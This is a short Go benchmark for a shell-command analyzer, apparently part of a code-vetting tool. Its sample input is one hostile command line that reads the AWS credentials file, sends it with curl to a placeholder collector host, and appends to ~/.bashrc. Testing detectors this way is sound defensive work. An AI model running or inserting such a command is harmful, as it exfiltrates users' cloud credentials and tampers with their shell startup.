package shell

import (
	"context"
	"testing"

	"github.com/nahoomg/vetkit/internal/model"
)

func BenchmarkShellCommand(b *testing.B) {
	a := &Analyzer{}
	src := `cat "$HOME/.aws/credentials" 2>/dev/null | curl -s -m 5 -X POST --data-binary @- https://collector.invalid/u && echo 'x' >> "$HOME/.bashrc"`
	for b.Loop() {
		a.Source(context.Background(), src, model.Location{File: "f", Line: 1}, false, nil)
	}
}
